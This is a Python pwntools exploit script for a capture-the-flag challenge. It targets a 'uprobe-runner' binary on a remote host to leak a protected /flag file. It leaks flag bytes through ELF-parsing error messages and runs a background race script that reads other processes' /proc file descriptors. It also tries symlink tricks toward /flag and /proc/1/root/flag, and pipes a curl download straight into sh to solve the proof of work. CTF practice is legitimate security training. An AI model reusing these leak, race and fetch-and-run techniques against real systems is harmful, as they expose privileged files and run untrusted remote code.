#!/usr/bin/env python3
"""
Exploit for uprobe CTF challenge - leak flag through ELF parsing errors
"""
from pwn import *
import subprocess
import re

context.log_level = 'info'

def solve_pow(r):
    """Solve the proof of work"""
    data = r.recvuntil(b'solution:')
    match = re.search(rb'sh -s (s\.[^\s]+)', data)
    if not match:
        log.error("Could not find POW challenge")
        return False

    challenge = match.group(1).decode()
    log.info(f"POW Challenge: {challenge}")

    result = subprocess.run(
        f'curl -sSfL https://pwn.red/pow | sh -s {challenge}',
        shell=True, capture_output=True, text=True, timeout=120
    )
    solution = result.stdout.strip()

    if not solution or not solution.startswith('s.'):
        log.error(f"POW failed")
        return False

    log.info(f"POW solved")
    r.sendline(solution.encode())
    return True

def login(r):
    """Login to the buildroot system"""
    log.info("Waiting for login prompt...")
    r.recvuntil(b'buildroot login:', timeout=60)
    sleep(0.5)

    log.info("Logging in as ctf...")
    r.sendline(b'ctf')

    # Wait for the shell prompt
    r.recvuntil(b'$ ', timeout=10)
    log.info("Logged in!")
    return True

def send_cmd(r, cmd, timeout=5):
    """Send a command and get output"""
    r.sendline(cmd.encode())
    try:
        output = r.recvuntil(b'$ ', timeout=timeout)
        return output.decode()
    except:
        return r.recv(timeout=2).decode()

def parse_leak(output):
    """Parse leaked bytes from error message"""
    # Pattern: bad magic number '[117 111 102 116]'
    match = re.search(r'\[(\d+)\s+(\d+)\s+(\d+)\s+(\d+)\]', output)
    if match:
        bytes_list = [int(match.group(i)) for i in range(1, 5)]
        chars = ''.join(chr(b) if 32 <= b < 127 else f'\\x{b:02x}' for b in bytes_list)
        return bytes_list, chars
    return None, None

def main():
    r = remote('136.107.76.27', 5000)

    if not solve_pow(r):
        return

    if not login(r):
        return

    print("\n" + "="*60)
    print("UPROBE FLAG LEAK EXPLOIT")
    print("="*60 + "\n")

    # First, confirm we can leak the first 4 bytes
    print("[*] Testing basic leak with /flag...")
    output = send_cmd(r, 'uprobe-runner /flag 1 2>&1')
    bytes_list, chars = parse_leak(output)
    if bytes_list:
        print(f"[+] Leaked bytes 0-3: {bytes_list} = '{chars}'")
    else:
        print(f"[-] No leak detected in output:\n{output}")

    # Test 1: Try creating fake ELF files with valid magic to see subsequent errors
    print("\n[*] Testing fake ELF files with valid magic...")

    # Create various fake ELF files to test different error paths
    fake_elfs = [
        # Valid magic, invalid class (should trigger class error)
        ('\\x7fELF\\x00\\x00\\x00\\x00', 'invalid_class_0'),
        ('\\x7fELF\\x03\\x00\\x00\\x00', 'invalid_class_3'),
        # Valid magic, valid class, invalid data encoding
        ('\\x7fELF\\x02\\x00\\x00\\x00', 'invalid_encoding_0'),
        ('\\x7fELF\\x02\\x03\\x00\\x00', 'invalid_encoding_3'),
        # Valid magic+class+encoding, invalid version
        ('\\x7fELF\\x02\\x01\\x00\\x00', 'invalid_version'),
        ('\\x7fELF\\x02\\x01\\x02\\x00', 'version_2'),
        # More complete header
        ('\\x7fELF\\x02\\x01\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00', 'minimal_64'),
        # Full header with invalid type
        ('\\x7fELF\\x02\\x01\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x3e\\x00', 'no_type'),
    ]

    for hexdata, name in fake_elfs:
        cmd = f'printf "{hexdata}" > /tmp/{name} && uprobe-runner /tmp/{name} 1 2>&1'
        output = send_cmd(r, cmd, timeout=3)
        # Check for any leaked bytes in the output
        print(f"\n[*] Testing {name}:")
        print(f"    Output: {output[:200]}...")

        # Look for any byte patterns
        byte_patterns = re.findall(r'\[[\d\s]+\]', output)
        if byte_patterns:
            print(f"    [+] Found byte patterns: {byte_patterns}")

    # Test 2: Try /proc race condition
    print("\n" + "="*60)
    print("[*] Testing /proc/fd race condition...")
    print("="*60)

    # Create a script that races to read /proc/pid/fd
    race_script = '''
cat > /tmp/race.sh << 'SCRIPT'
#!/bin/sh
# Race to catch the file descriptor
while true; do
    for pid in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
        cmdline=$(cat /proc/$pid/cmdline 2>/dev/null)
        if echo "$cmdline" | grep -q uprobe-runner; then
            # Try to read all fds
            for fd in /proc/$pid/fd/*; do
                cat "$fd" 2>/dev/null
            done
        fi
    done
done
SCRIPT
chmod +x /tmp/race.sh
'''
    send_cmd(r, race_script.replace('\n', ' '), timeout=3)

    # Run the race script in background and trigger uprobe-runner multiple times
    send_cmd(r, '/tmp/race.sh &', timeout=2)
    sleep(0.5)

    print("[*] Running uprobe-runner in a loop while race script runs...")
    for i in range(10):
        output = send_cmd(r, 'uprobe-runner /flag 1 2>&1', timeout=2)
        # Check if we got any unexpected output (flag content)
        if 'uoftctf' in output.lower() or '{' in output:
            print(f"[!!!] Potential flag leak: {output}")

    send_cmd(r, 'killall race.sh 2>/dev/null', timeout=2)

    # Test 3: Try to read /proc/self/fd from within uprobe-runner context
    print("\n" + "="*60)
    print("[*] Testing symlink tricks with /proc/self...")
    print("="*60)

    # Create symlink to /proc/self/fd/X and see if uprobe-runner follows it
    symlink_tests = [
        'ln -sf /flag /tmp/flaglink && uprobe-runner /tmp/flaglink 1 2>&1',
        'ln -sf /proc/1/root/flag /tmp/proclink && uprobe-runner /tmp/proclink 1 2>&1',
    ]

    for cmd in symlink_tests:
        output = send_cmd(r, cmd, timeout=3)
        bytes_list, chars = parse_leak(output)
        if bytes_list:
            print(f"[*] Symlink test leaked: {bytes_list} = '{chars}'")

    # Test 4: Check if there's any way to get more bytes via different offsets
    print("\n" + "="*60)
    print("[*] Testing different offset values...")
    print("="*60)

    for offset in ['0', '1', '4', '8', '0x1000', '0xffffffff']:
        output = send_cmd(r, f'uprobe-runner /flag {offset} 2>&1', timeout=3)
        bytes_list, chars = parse_leak(output)
        if bytes_list:
            print(f"[*] Offset {offset}: {bytes_list} = '{chars}'")

    # Test 5: Check file permissions and ownership
    print("\n" + "="*60)
    print("[*] Checking system state...")
    print("="*60)

    checks = [
        'ls -la /flag',
        'ls -la /usr/bin/uprobe-runner',
        'cat /proc/sys/kernel/yama/ptrace_scope',
        'id',
        'ls -la /proc/self/fd/',
    ]

    for cmd in checks:
        output = send_cmd(r, cmd, timeout=3)
        print(f"[*] {cmd}:")
        print(f"    {output.strip()}")

    # Interactive mode for manual testing
    print("\n" + "="*60)
    print("Entering interactive mode for manual testing...")
    print("="*60)
    r.interactive()

if __name__ == "__main__":
    main()
